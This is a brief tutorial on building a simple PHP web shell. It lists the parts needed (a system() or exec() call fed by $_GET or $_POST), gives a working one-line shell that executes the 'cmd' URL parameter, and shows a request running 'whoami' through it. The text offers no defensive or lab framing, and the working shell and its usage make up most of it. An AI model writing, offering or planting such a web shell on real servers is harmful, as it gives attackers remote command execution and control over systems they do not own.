To setup a simple web shell, there needs to be a few things.  There needs to be either a system() or exec() function and there has to be either a $_GET[] or $_POST[] too.  There also has to be a <?php at the beginning and a ?> at the end to show that it is in php.

An example of a simple webshell would be:

<?php
echo '<pre>'. exec($_GET['cmd']) .'<pre>';
?>

The way to input something into this via the url would be:

http://url_of_webserver/shell.php?cmd=whoami